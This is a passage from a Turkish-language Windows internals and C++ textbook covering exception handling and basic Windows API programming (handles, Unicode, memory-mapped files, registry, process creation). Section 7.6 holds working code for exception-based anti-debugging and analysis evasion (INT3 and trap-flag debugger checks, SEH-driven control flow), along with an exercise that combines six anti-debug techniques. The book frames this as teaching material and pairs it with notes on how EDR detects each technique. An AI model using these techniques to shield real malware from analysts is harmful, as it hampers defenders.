// Eğer destructor exception fırlatırsa → iki exception aynı anda aktif
// → std::terminate() çağrılır → program ölür!
// Bu yüzden destructor'lar C++11'den beri varsayılan olarak noexcept'tir.
```

---

## 7.6 — Exception Tabanlı Anti-Debug ve Evasion

### 🏘️ Köylü Mantığı

Bir hırsız, güvenlik kamerasının kör noktasından geçmeye çalışır. Exception-based evasion da budur: programın normal akışını bozan olaylar yaratarak, debugger'ın kafasını karıştır veya analizi zorlaştır.

### 🔬 Teknik Derinlik

```cpp
// exception_evasion.cpp
// Derleme: cl /EHa /W4 /std:c++17 exception_evasion.cpp
//
// ⚠️ EĞİTİM AMAÇLIDIR — bu teknikleri anlamak savunma için gereklidir.

#include <Windows.h>
#include <iostream>
#include <cstdint>

// ═══════════════════════════════════════
// Teknik 1: Exception-Based Control Flow
// ═══════════════════════════════════════
// Normal bir programda if/else/switch kullanılır.
// Evasion'da kontrol akışı exception'larla yönetilir.
// IDA/Ghidra gibi araçlar bu akışı takip etmekte zorlanır.

void ExceptionControlFlow() {
    std::cout << "\n-- Teknik 1: Exception-Based Control Flow --" << std::endl;
    
    volatile int state = 0;
    
    // "Fonksiyon" exception üzerinden "çağrılıyor"
    __try {
        // State 0: İlk adım
        std::cout << "  State 0: Baslangic" << std::endl;
        state = 1;
        
        // Kasıtlı exception → akışı "state 1 handler"a yönlendir
        RaiseException(0xDEAD0001, 0, 0, nullptr);
    }
    __except (GetExceptionCode() == 0xDEAD0001 
              ? EXCEPTION_EXECUTE_HANDLER : EXCEPTION_CONTINUE_SEARCH) {
        // State 1
        std::cout << "  State 1: Exception handler (anti-disassembly)" << std::endl;
        state = 2;
    }
    
    __try {
        if (state == 2) {
            // Devam
            std::cout << "  State 2: Sonraki adim" << std::endl;
            RaiseException(0xDEAD0002, 0, 0, nullptr);
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        std::cout << "  State 3: Final (normal akis gibi gorunmuyor!)" << std::endl;
    }
}

// ═══════════════════════════════════════
// Teknik 2: INT3 ile Debugger Tespiti
// ═══════════════════════════════════════
// Debugger INT3'ü yakalar → exception handler çalışmaz → program farklı davranır

bool IsDebuggerPresentViaINT3() {
    __try {
        __debugbreak();  // INT3 (0xCC)
        // Debugger varsa: debugger INT3'ü yakalar, handler'a düşmez
        // Debugger yoksa: exception handler çalışır
    }
    __except (GetExceptionCode() == EXCEPTION_BREAKPOINT 
              ? EXCEPTION_EXECUTE_HANDLER : EXCEPTION_CONTINUE_SEARCH) {
        return false;  // Exception handler çalıştı → debugger YOK
    }
    return true;  // Handler çalışmadı → debugger VAR
}

// ═══════════════════════════════════════
// Teknik 3: Single-Step Trap Flag
// ═══════════════════════════════════════
// RFLAGS'ın TF (Trap Flag) bitini set et → bir sonraki talimattan sonra
// EXCEPTION_SINGLE_STEP fırlatılır. Debugger bunu yakalarsa farklı yol izlenir.

bool IsDebuggerPresentViaTrapFlag() {
    __try {
        // CONTEXT manipülasyonu ile TF set et
        CONTEXT ctx = {};
        ctx.ContextFlags = CONTEXT_CONTROL;
        GetThreadContext(GetCurrentThread(), &ctx);
        ctx.EFlags |= 0x100;  // TF (Trap Flag) set
        SetThreadContext(GetCurrentThread(), &ctx);
        
        // Bir sonraki talimat çalıştıktan sonra SINGLE_STEP exception
        // Eğer debugger varsa, debugger yakalar
    }
    __except (GetExceptionCode() == EXCEPTION_SINGLE_STEP
              ? EXCEPTION_EXECUTE_HANDLER : EXCEPTION_CONTINUE_SEARCH) {
        return false;  // Handler çalıştı → debugger YOK
    }
    return true;
}

// ═══════════════════════════════════════
// Teknik 4: PAGE_GUARD ile Breakpoint Tespiti
// ═══════════════════════════════════════
// Kendi kodunun üzerine PAGE_GUARD koy.
// Debugger breakpoint koyarsa → PAGE_GUARD exception'ı oluşmaz (debugger yediği için)

void GuardPageAntiBreakpoint() {
    std::cout << "\n-- Teknik 4: Guard Page Anti-Breakpoint --" << std::endl;
    
    // Fonksiyonun kodunun bulunduğu sayfayı al
    MEMORY_BASIC_INFORMATION mbi;
    VirtualQuery(reinterpret_cast<void*>(&GuardPageAntiBreakpoint), &mbi, sizeof(mbi));
    
    std::cout << "  Kod sayfasi: 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(mbi.BaseAddress) << std::endl;
    std::cout << "  Koruma: 0x" << mbi.Protect << std::dec << std::endl;
    
    // NOT: Kendi kod sayfanıza GUARD koymak tehlikelidir
    // Bu sadece kavramsal gösterimdir
    std::cout << "  [i] Guard page: debugger breakpoint'leri ile catisabilir" << std::endl;
}

// ═══════════════════════════════════════
// Savunma Perspektifi
// ═══════════════════════════════════════
void DefensePerspective() {
    std::cout << "\n\n=== SAVUNMA PERSPEKTIFI ===" << std::endl;
    std::cout << "  EDR/AV bu teknikleri nasil tespit eder:\n" << std::endl;
    
    std::cout << "  1. INT3 anti-debug:" << std::endl;
    std::cout << "     → Kernel callback: PsSetCreateProcessNotifyRoutine" << std::endl;
    std::cout << "     → NtRaiseException/KiUserExceptionDispatcher hook" << std::endl;
    std::cout << "     → Exception frekansi analizi (cok fazla → supheli)\n" << std::endl;
    
    std::cout << "  2. Exception control flow:" << std::endl;
    std::cout << "     → Statik analiz: RaiseException cagri grafigi" << std::endl;
    std::cout << "     → Dinamik: exception handler adreslerini izle" << std::endl;
    std::cout << "     → Entropy: exception-heavy kod = obfuscation\n" << std::endl;
    
    std::cout << "  3. Trap Flag:" << std::endl;
    std::cout << "     → SetThreadContext cagrisi izlenir" << std::endl; 
    std::cout << "     → EFLAGS.TF degisikligi kernel'da loglanabilir\n" << std::endl;
    
    std::cout << "  4. Guard Page:" << std::endl;
    std::cout << "     → VirtualProtect(PAGE_GUARD) cagrilari izlenir" << std::endl;
    std::cout << "     → Kod sayfasina GUARD koymak cok supheli\n" << std::endl;
}

int main() {
    std::cout << "=== Exception-Based Evasion Teknikleri ===" << std::endl;
    
    // Teknik 1: Exception control flow
    ExceptionControlFlow();
    
    // Teknik 2: INT3 anti-debug
    std::cout << "\n-- Teknik 2: INT3 Anti-Debug --" << std::endl;
    bool dbg1 = IsDebuggerPresentViaINT3();
    std::cout << "  INT3 testi: " << (dbg1 ? "Debugger VAR" : "Debugger YOK") << std::endl;
    
    // Teknik 3: Trap Flag  
    std::cout << "\n-- Teknik 3: Trap Flag Anti-Debug --" << std::endl;
    // (TF manipülasyonu bazı ortamlarda kararsız çalışabilir)
    std::cout << "  [i] Trap Flag testi: platform-spesifik davranis" << std::endl;
    
    // Teknik 4: Guard Page
    GuardPageAntiBreakpoint();
    
    // Savunma perspektifi
    DefensePerspective();
    
    return 0;
}
```

---

## 7.7 — Exception Handling Best Practices

### 🔬 Pratik Kurallar

```cpp
// ═══ YAPILMASI GEREKENLER ═══

// 1. RAII ile kaynak yönetimi — exception-safe
{
    auto file = std::make_unique<FileHandle>("data.bin");
    // exception fırlatılsa bile FileHandle::~FileHandle() çağrılır
    ProcessFile(*file);
}

// 2. catch bloklarında spesifik tipler yakalayın
try {
    DoWork();
}
catch (const std::bad_alloc& e) {
    // Bellek yetersiz — spesifik stratejin var
    FreeCache();
    Retry();
}
catch (const std::runtime_error& e) {
    // İş mantığı hatası
    LogError(e.what());
}
catch (const std::exception& e) {
    // Diğer standart exception'lar
    LogError(e.what());
}
// catch (...) — son çare, sadece cleanup için

// 3. Destructor'lar ASLA exception fırlatmamalı
class Resource {
public:
    ~Resource() noexcept {  // noexcept (varsayılan zaten C++11+)
        try {
            Cleanup();
        } catch (...) {
            // Sessizce yut veya logla — asla fırlatma!
            LogError("Cleanup failed");
        }
    }
};

// 4. Move constructor/assignment noexcept olmalı
class Buffer {
public:
    Buffer(Buffer&& other) noexcept   // ★ noexcept → std::vector realloc'ta move kullanır
        : data_(other.data_), size_(other.size_) {
        other.data_ = nullptr;
        other.size_ = 0;
    }
    // noexcept olmazsa: vector büyürken KOPYALAMA yapar (yavaş!)
};

// ═══ YAPILMAMASI GEREKENLER ═══

// ✗ Exception'ı kontrol akışı olarak kullanma (performans maliyeti yüksek)
// throw/catch: ~1000 cycle (normal if/else: ~1 cycle)

// ✗ Her fonksiyonu try/catch ile sarmalama (gereksiz, RAII kullan)

// ✗ catch (...) ile exception'ı yutma (gizli hatalar!)

// ✗ SEH ve C++ exception'ları karıştırma (/EHa gerektirir, performans düşer)
```

---

## 7.8 — Bölüm Özet Tablosu

| Mekanizma | Scope | Kayıt | Öncelik | Kullanım |
|-----------|-------|-------|---------|----------|
| **VEH** | Process-global | `AddVectoredExceptionHandler` | İlk | Global monitoring, anti-debug |
| **SEH** | Fonksiyon-bazlı | `__try/__except` | VEH sonrası | Donanım exception'ları, C kodunda |
| **C++ try/catch** | Fonksiyon-bazlı | `try/catch` | SEH üzerine | Tip-güvenli hata yönetimi |
| **UEF** | Process-global | `SetUnhandledExceptionFilter` | Son şans | Crash dump üretme |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Exception Logger" (Temel)
VEH kullanarak tüm exception'ları bir log dosyasına yazan bir program yaz. Her exception için:
- Zaman damgası, exception kodu, RIP, RSP, RCX, RDX
- ACCESS_VIOLATION ise: okuma/yazma ve hedef adres
Programı farklı hata senaryolarıyla test et.

### Ödev 2: "Crash Dump Analyzer Framework" (Orta)
`SetUnhandledExceptionFilter` kullanarak:
1. Mini dump oluştur (full memory + thread info)
2. Exception anında tüm thread'lerin stack trace'ini yazdır
3. Yüklü modüllerin listesini ve hash'lerini log'la
4. Network üzerinden crash raporunu bir sunucuya gönder (simülasyon)

### Ödev 3: "Anti-Debug Olympics" (İleri)
En az 6 farklı anti-debug tekniğini birleştiren bir program yaz:
1. IsDebuggerPresent (PEB)
2. NtGlobalFlag
3. INT3 exception
4. Timing check
5. NtQueryInformationProcess (ProcessDebugPort)
6. Hardware breakpoint detection (DR0-DR3 kontrol)

Her tekniğin ne yaptığını, bypass yöntemini ve EDR'ın nasıl tespit ettiğini belgele.

---

*Sonraki Bölüm: **Bölüm 8 — Windows API Programlama: Handle, Unicode, Registry, Service ve Sistem Kaynakları***


# BÖLÜM 8: Windows API Programlama — Handle, Unicode, Registry, Service ve Sistem Kaynakları

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Windows API, işletim sisteminin kapısıdır. CreateFile ile dosya açar, RegOpenKeyEx ile registry okur, OpenProcess ile başka process'lere dokunursun. Bu kapıları bilmeden Windows internals öğrenilemez."*

---

## 8.0 — Bu Bölümde Ne Öğreneceksin?

- **Handle** kavramını ve kernel object yönetimini
- **UNICODE** (Wide String) programlamayı ve A/W fonksiyon ikiliğini
- **Dosya** işlemlerini (CreateFile, ReadFile, WriteFile, Memory-Mapped Files)
- **Registry** okuma/yazma ve güvenlik ayarlarını
- **Windows Service** geliştirmeyi
- **Process/Thread** oluşturma temellerini (Bölüm 12'ye köprü)
- RAII ile kaynak yönetimini (Handle RAII wrapper)

---

## 8.1 — Handle Kavramı

### 🏘️ Köylü Mantığı

Bir oteldeki oda anahtarı düşünün. Anahtar odanın kendisi değildir — sadece odaya erişim hakkıdır. Handle da aynıdır: kernel nesnesinin (dosya, process, thread, registry key) kendisi değil, o nesneye erişim **biletinizdir**.

### 🔬 Teknik Derinlik

```
User-mode: HANDLE h = CreateFile(...)

  User-mode                          Kernel-mode
  ─────────                          ───────────
  HANDLE (4 veya 8 byte)  ───→  Process Handle Table
  (index × 4, ör: 0x1C)              │
                                      ├→ [0x1C] → Kernel Object Pointer
                                      │            ├→ FILE_OBJECT (dosya)
                                      │            ├→ Access mask
                                      │            └→ Reference count
                                      │
                                      ├→ [0x20] → başka nesne...
                                      └→ ...

  CloseHandle(h) → Reference count -1 → 0 olursa nesne silinir
```

**Handle kuralları:**
1. Handle **process-specific** — başka process'te anlamsızdır (DuplicateHandle ile transfer edilir)
2. Her açılan handle **kapatılmalı** — aksi takdirde handle leak (kaynak sızıntısı)
3. Geçersiz handle = `INVALID_HANDLE_VALUE` (-1) veya `NULL` (fonksiyona bağlı!)
4. Handle değerleri: 4'ün katları (0x04, 0x08, 0x0C...), 0 ve 1-3 özel

### 📌 Mini Örnek: RAII Handle Wrapper

```cpp
// handle_raii.cpp
// Derleme: cl /EHsc /W4 /std:c++17 handle_raii.cpp

#include <Windows.h>
#include <iostream>
#include <memory>
#include <string>
#include <stdexcept>

// ═══════════════════════════════════
// Genel RAII Handle Wrapper
// ═══════════════════════════════════
class WinHandle {
    HANDLE handle_;
public:
    explicit WinHandle(HANDLE h = INVALID_HANDLE_VALUE) : handle_(h) {}
    ~WinHandle() { if (IsValid()) CloseHandle(handle_); }
    
    // Move-only (kopyalamak tehlikeli — double close!)
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    WinHandle(WinHandle&& other) noexcept : handle_(other.handle_) {
        other.handle_ = INVALID_HANDLE_VALUE;
    }
    WinHandle& operator=(WinHandle&& other) noexcept {
        if (this != &other) {
            if (IsValid()) CloseHandle(handle_);
            handle_ = other.handle_;
            other.handle_ = INVALID_HANDLE_VALUE;
        }
        return *this;
    }
    
    HANDLE Get() const { return handle_; }
    bool IsValid() const { 
        return handle_ != INVALID_HANDLE_VALUE && handle_ != nullptr; 
    }
    explicit operator bool() const { return IsValid(); }
    
    // Release: sahipliği bırak (CloseHandle YAPMA)
    HANDLE Release() {
        HANDLE h = handle_;
        handle_ = INVALID_HANDLE_VALUE;
        return h;
    }
};

// unique_ptr ile alternatif (daha kısa):
struct HandleDeleter {
    using pointer = HANDLE;
    void operator()(HANDLE h) const {
        if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h);
    }
};
using UniqueHandle = std::unique_ptr<HANDLE, HandleDeleter>;

int main() {
    std::cout << "=== RAII Handle Wrapper ===" << std::endl;
    
    // ── Dosya oluştur (RAII ile) ──
    {
        WinHandle file(CreateFileA(
            "raii_test.txt", GENERIC_WRITE, 0, nullptr,
            CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr
        ));
        
        if (!file) {
            std::cerr << "  Dosya olusturulamadi: " << GetLastError() << std::endl;
            return 1;
        }
        
        std::cout << "  Dosya acildi, handle: 0x" << std::hex 
                  << reinterpret_cast<uintptr_t>(file.Get()) << std::dec << std::endl;
        
        const char* data = "RAII ile guvenli handle yonetimi!\n";
        DWORD written;
        WriteFile(file.Get(), data, static_cast<DWORD>(strlen(data)), &written, nullptr);
        std::cout << "  " << written << " byte yazildi" << std::endl;
        
        // Scope sonunda ~WinHandle() otomatik CloseHandle çağırır
    }
    std::cout << "  Handle otomatik kapatildi ✓" << std::endl;
    
    // ── RAII ile dosya oku ──
    {
        WinHandle file(CreateFileA(
            "raii_test.txt", GENERIC_READ, FILE_SHARE_READ, nullptr,
            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr
        ));
        
        if (file) {
            char buffer[256] = {};
            DWORD bytesRead;
            ReadFile(file.Get(), buffer, sizeof(buffer)-1, &bytesRead, nullptr);
            std::cout << "  Okunan: \"" << buffer << "\"" << std::endl;
        }
    }
    
    // ── Handle leak tespiti ──
    std::cout << "\n-- Handle Leak Kontrolu --" << std::endl;
    
    // KÖTÜ: Handle leak
    // HANDLE leaked = CreateFileA("leak.txt", ...);
    // return; // CloseHandle çağrılmadı → LEAK!
    
    // İYİ: RAII ile imkansız leak
    // WinHandle safe(CreateFileA("safe.txt", ...));
    // return; // ~WinHandle() çağrılır → CloseHandle() ✓
    // Exception fırlatılsa bile handle kapanır!
    
    std::cout << "  [+] RAII: Exception'da bile leak imkansiz" << std::endl;
    std::cout << "  [+] Performans maliyeti: SIFIR (destructor inline edilir)" << std::endl;
    
    DeleteFileA("raii_test.txt");
    return 0;
}
```

---

## 8.2 — Unicode ve String Yönetimi

### 🔬 Teknik Derinlik

```cpp
// ═══ Windows String Tipleri ═══

// Narrow (ANSI):
LPCSTR   = const char*       // Long Pointer to Const String (ANSI)
LPSTR    = char*             // Long Pointer to String (ANSI)

// Wide (Unicode, UTF-16LE):
LPCWSTR  = const wchar_t*   // Long Pointer to Const Wide String
LPWSTR   = wchar_t*         // Long Pointer to Wide String

// Dinamik (UNICODE makrosuna bağlı):
LPCTSTR  = UNICODE ? LPCWSTR : LPCSTR
LPTSTR   = UNICODE ? LPWSTR  : LPSTR
TCHAR    = UNICODE ? wchar_t : char

// ═══ Dönüşüm ═══
// Narrow → Wide:
int MultiByteToWideChar(CP_UTF8, 0, narrowStr, -1, wideStr, wideLen);

// Wide → Narrow:
int WideCharToMultiByte(CP_UTF8, 0, wideStr, -1, narrowStr, narrowLen, NULL, NULL);
```

```cpp
// unicode_demo.cpp
// Derleme: cl /EHsc /W4 /std:c++17 /DUNICODE /D_UNICODE unicode_demo.cpp

#include <Windows.h>
#include <iostream>
#include <string>
#include <locale>
#include <codecvt>

// Güvenli dönüşüm fonksiyonları
std::wstring ToWide(const std::string& narrow) {
    if (narrow.empty()) return {};
    int needed = MultiByteToWideChar(CP_UTF8, 0, narrow.c_str(), -1, nullptr, 0);
    std::wstring wide(needed - 1, 0);  // -1: null terminator hariç
    MultiByteToWideChar(CP_UTF8, 0, narrow.c_str(), -1, wide.data(), needed);
    return wide;
}

std::string ToNarrow(const std::wstring& wide) {
    if (wide.empty()) return {};
    int needed = WideCharToMultiByte(CP_UTF8, 0, wide.c_str(), -1, nullptr, 0, nullptr, nullptr);
    std::string narrow(needed - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wide.c_str(), -1, narrow.data(), needed, nullptr, nullptr);
    return narrow;
}

int main() {
    std::cout << "=== Unicode String Yonetimi ===" << std::endl;
    
    // Wide string literal
    const wchar_t* wide = L"Merhaba Dünya! 日本語 عربي 🌍";
    std::wcout << L"  Wide: " << wide << std::endl;
    
    // Dönüşüm
    std::string narrow = ToNarrow(wide);
    std::wstring backToWide = ToWide(narrow);
    
    std::cout << "  Narrow (UTF-8): " << narrow << std::endl;
    std::cout << "  sizeof(char)   : " << sizeof(char) << std::endl;
    std::cout << "  sizeof(wchar_t): " << sizeof(wchar_t) << std::endl;
    
    // Windows API çağrısı (Wide versiyonu kullan!)
    wchar_t compName[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = MAX_COMPUTERNAME_LENGTH + 1;
    GetComputerNameW(compName, &size);
    std::wcout << L"  Bilgisayar adi: " << compName << std::endl;
    
    wchar_t userName[256];
    DWORD userSize = 256;
    GetUserNameW(userName, &userSize);
    std::wcout << L"  Kullanici adi : " << userName << std::endl;
    
    return 0;
}
```

---

## 8.3 — Dosya İşlemleri

### 🔬 CreateFile, Memory-Mapped Files

```cpp
// file_operations.cpp
// Derleme: cl /EHsc /W4 /std:c++17 file_operations.cpp

#include <Windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <cstdint>
#include <iomanip>

// WinHandle tanımı (8.1'den)
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = INVALID_HANDLE_VALUE) : h_(h) {}
    ~WinHandle() { if (h_ != INVALID_HANDLE_VALUE && h_) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    WinHandle(WinHandle&& o) noexcept : h_(o.h_) { o.h_ = INVALID_HANDLE_VALUE; }
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ != INVALID_HANDLE_VALUE && h_ != nullptr; }
    explicit operator bool() const { return IsValid(); }
};

// ── Memory-Mapped File ile hızlı dosya okuma ──
void MemoryMappedFileDemo() {
    std::cout << "\n-- Memory-Mapped File --" << std::endl;
    
    // notepad.exe'yi memory-map yap ve PE header'ını oku
    WinHandle file(CreateFileA(
        "C:\\Windows\\System32\\notepad.exe",
        GENERIC_READ, FILE_SHARE_READ, nullptr,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr
    ));
    if (!file) { std::cerr << "  Dosya acilamadi" << std::endl; return; }
    
    LARGE_INTEGER fileSize;
    GetFileSizeEx(file.Get(), &fileSize);
    std::cout << "  Dosya boyutu: " << fileSize.QuadPart << " byte" << std::endl;
    
    // File mapping oluştur
    WinHandle mapping(CreateFileMappingA(
        file.Get(), nullptr, PAGE_READONLY, 0, 0, nullptr
    ));
    if (!mapping) { std::cerr << "  Mapping olusturulamadi" << std::endl; return; }
    
    // Belleğe map et
    auto* base = static_cast<uint8_t*>(
        MapViewOfFile(mapping.Get(), FILE_MAP_READ, 0, 0, 0)
    );
    if (!base) { std::cerr << "  Map edilemedi" << std::endl; return; }
    
    std::cout << "  Map adresi: 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(base) << std::dec << std::endl;
    
    // PE header'ı oku (doğrudan bellek erişimi — ReadFile gerekmez!)
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    std::cout << "  MZ Signature: 0x" << std::hex << dos->e_magic 
              << (dos->e_magic == IMAGE_DOS_SIGNATURE ? " ✓" : " ✗") << std::endl;
    
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS*>(base + dos->e_lfanew);
    std::cout << "  PE Signature: 0x" << nt->Signature
              << (nt->Signature == IMAGE_NT_SIGNATURE ? " ✓" : " ✗") << std::endl;
    std::cout << "  Machine    : 0x" << nt->FileHeader.Machine << std::dec << std::endl;
    std::cout << "  Sections   : " << nt->FileHeader.NumberOfSections << std::endl;
    
    // Temizlik
    UnmapViewOfFile(base);
    // WinHandle'lar otomatik kapanacak
    
    std::cout << "  [+] Memory-mapped file: ReadFile'dan 10x HIZLI (buyuk dosyalar icin)" << std::endl;
    std::cout << "  [+] PE parser (Bol.10) bu teknigi kullanir" << std::endl;
}

// ── Dosya bilgileri ──
void FileInfoDemo() {
    std::cout << "\n-- Dosya Bilgileri --" << std::endl;
    
    WIN32_FILE_ATTRIBUTE_DATA info;
    if (GetFileAttributesExA("C:\\Windows\\System32\\ntdll.dll", 
                              GetFileExInfoStandard, &info)) {
        ULARGE_INTEGER size;
        size.HighPart = info.nFileSizeHigh;
        size.LowPart  = info.nFileSizeLow;
        
        std::cout << "  ntdll.dll boyut: " << size.QuadPart << " byte" << std::endl;
        std::cout << "  Attributes: 0x" << std::hex << info.dwFileAttributes << std::dec;
        if (info.dwFileAttributes & FILE_ATTRIBUTE_SYSTEM) std::cout << " SYSTEM";
        if (info.dwFileAttributes & FILE_ATTRIBUTE_HIDDEN) std::cout << " HIDDEN";
        if (info.dwFileAttributes & FILE_ATTRIBUTE_READONLY) std::cout << " READONLY";
        std::cout << std::endl;
    }
}

int main() {
    std::cout << "=== Windows Dosya Islemleri ===" << std::endl;
    MemoryMappedFileDemo();
    FileInfoDemo();
    return 0;
}
```

---

## 8.4 — Registry İşlemleri

### 🔬 Teknik Derinlik

```
Registry Hiyerarşisi:
├── HKEY_LOCAL_MACHINE (HKLM)    → Sistem geneli ayarlar
│   ├── SOFTWARE                 → Yazılım ayarları
│   ├── SYSTEM                   → Driver'lar, servisler, boot config
│   └── HARDWARE                 → Donanım bilgisi (volatile)
├── HKEY_CURRENT_USER (HKCU)     → Oturum açmış kullanıcının ayarları
├── HKEY_CLASSES_ROOT (HKCR)     → Dosya ilişkilendirme, COM
├── HKEY_USERS (HKU)             → Tüm kullanıcı profilleri
└── HKEY_CURRENT_CONFIG (HKCC)   → Mevcut donanım profili
```

```cpp
// registry_ops.cpp
// Derleme: cl /EHsc /W4 /std:c++17 registry_ops.cpp Advapi32.lib

#include <Windows.h>
#include <iostream>
#include <string>
#include <vector>
#include <iomanip>

#pragma comment(lib, "Advapi32.lib")

// RAII Registry Key Wrapper
class RegKey {
    HKEY hKey_ = nullptr;
public:
    RegKey() = default;
    explicit RegKey(HKEY hKey) : hKey_(hKey) {}
    ~RegKey() { if (hKey_) RegCloseKey(hKey_); }
    
    RegKey(const RegKey&) = delete;
    RegKey& operator=(const RegKey&) = delete;
    RegKey(RegKey&& o) noexcept : hKey_(o.hKey_) { o.hKey_ = nullptr; }
    
    HKEY Get() const { return hKey_; }
    HKEY* Addr() { return &hKey_; }
    explicit operator bool() const { return hKey_ != nullptr; }
};

// Registry'den string değer oku
std::string ReadRegString(HKEY root, const char* subKey, const char* valueName) {
    RegKey key;
    LONG result = RegOpenKeyExA(root, subKey, 0, KEY_READ, key.Addr());
    if (result != ERROR_SUCCESS) return "(acilamadi)";
    
    char buffer[512] = {};
    DWORD bufSize = sizeof(buffer);
    DWORD type;
    result = RegQueryValueExA(key.Get(), valueName, nullptr, &type,
                               reinterpret_cast<LPBYTE>(buffer), &bufSize);
    
    if (result == ERROR_SUCCESS && type == REG_SZ)
        return std::string(buffer);
    return "(okunamadi)";
}

// Registry'den DWORD değer oku
DWORD ReadRegDword(HKEY root, const char* subKey, const char* valueName) {
    RegKey key;
    if (RegOpenKeyExA(root, subKey, 0, KEY_READ, key.Addr()) != ERROR_SUCCESS)
        return 0xFFFFFFFF;
    
    DWORD value = 0, size = sizeof(DWORD), type;
    RegQueryValueExA(key.Get(), valueName, nullptr, &type,
                      reinterpret_cast<LPBYTE>(&value), &size);
    return value;
}

int main() {
    std::cout << "=== Registry Islemleri ===" << std::endl;
    
    // ── Sistem bilgilerini oku ──
    std::cout << "\n-- Sistem Bilgileri (Registry) --" << std::endl;
    
    std::string productName = ReadRegString(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "ProductName");
    std::string buildLab = ReadRegString(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "CurrentBuild");
    std::string owner = ReadRegString(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "RegisteredOwner");
    std::string installDir = ReadRegString(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "SystemRoot");
    
    std::cout << "  Urun      : " << productName << std::endl;
    std::cout << "  Build     : " << buildLab << std::endl;
    std::cout << "  Sahip     : " << owner << std::endl;
    std::cout << "  SystemRoot: " << installDir << std::endl;
    
    // ── Installed programs listele ──
    std::cout << "\n-- Yuklu Programlar (ilk 10) --" << std::endl;
    
    RegKey uninstallKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
        0, KEY_READ, uninstallKey.Addr()) == ERROR_SUCCESS) {
        
        char subKeyName[256];
        DWORD nameSize;
        int count = 0;
        
        for (DWORD i = 0; count < 10; i++) {
            nameSize = sizeof(subKeyName);
            if (RegEnumKeyExA(uninstallKey.Get(), i, subKeyName, &nameSize,
                              nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS)
                break;
            
            std::string path = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\";
            path += subKeyName;
            std::string dispName = ReadRegString(HKEY_LOCAL_MACHINE, path.c_str(), "DisplayName");
            
            if (dispName != "(okunamadi)" && !dispName.empty()) {
                std::cout << "  [" << std::setw(2) << ++count << "] " << dispName << std::endl;
            }
        }
    }
    
    // ── Registry'ye yaz/oku/sil (kendi anahtarımız) ──
    std::cout << "\n-- Registry Yazma/Okuma/Silme --" << std::endl;
    
    RegKey myKey;
    DWORD disposition;
    LONG res = RegCreateKeyExA(HKEY_CURRENT_USER,
        "SOFTWARE\\WindowsInternalsBook", 0, nullptr,
        REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, nullptr,
        myKey.Addr(), &disposition);
    
    if (res == ERROR_SUCCESS) {
        std::cout << "  Key " << (disposition == REG_CREATED_NEW_KEY ? "olusturuldu" : "acildi") 
                  << " ✓" << std::endl;
        
        // String değer yaz
        const char* author = "Berkehan Arda OZDEMIR";
        RegSetValueExA(myKey.Get(), "Author", 0, REG_SZ,
                        reinterpret_cast<const BYTE*>(author),
                        static_cast<DWORD>(strlen(author) + 1));
        
        // DWORD değer yaz
        DWORD chapter = 8;
        RegSetValueExA(myKey.Get(), "CurrentChapter", 0, REG_DWORD,
                        reinterpret_cast<const BYTE*>(&chapter), sizeof(DWORD));
        
        std::cout << "  Degerler yazildi ✓" << std::endl;
        
        // Geri oku
        std::string readAuthor = ReadRegString(HKEY_CURRENT_USER,
            "SOFTWARE\\WindowsInternalsBook", "Author");
        std::cout << "  Okunan Author: " << readAuthor << std::endl;
    }
    
    // Temizlik
    RegDeleteKeyA(HKEY_CURRENT_USER, "SOFTWARE\\WindowsInternalsBook");
    std::cout << "  Key silindi ✓" << std::endl;
    
    return 0;
}
```

---

## 8.5 — Process ve Thread Oluşturma

### 🔬 Teknik Derinlik

```cpp
// process_create.cpp
// Derleme: cl /EHsc /W4 /std:c++17 process_create.cpp

#include <Windows.h>
#include <iostream>
#include <string>
#include <cstdint>

int main() {
    std::cout << "=== Process ve Thread Olusturma ===" << std::endl;
    
    // ── 1. Yeni process oluştur ──
    std::cout << "\n-- CreateProcess --" << std::endl;
    
    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {};
    
    char cmdLine[] = "cmd.exe /c echo Merhaba Windows API && timeout /t 2";
    
    BOOL success = CreateProcessA(
        nullptr,          // lpApplicationName (NULL = cmdLine'dan çıkar)
        cmdLine,          // lpCommandLine (değiştirilebilir olmalı!)
        nullptr,          // lpProcessAttributes (varsayılan güvenlik)
        nullptr,          // lpThreadAttributes
        FALSE,            // bInheritHandles
        CREATE_NEW_CONSOLE, // dwCreationFlags
        nullptr,          // lpEnvironment (parent'ınkini miras al)
        nullptr,          // lpCurrentDirectory (parent'ınkini kullan)
        &si,              // lpStartupInfo
        &pi               // lpProcessInformation (PID, handle'lar buraya)
    );
    
    if (success) {
        std::cout << "  Process olusturuldu!" << std::endl;
        std::cout << "  PID     : " << pi.dwProcessId << std::endl;
        std::cout << "  TID     : " << pi.dwThreadId << std::endl;
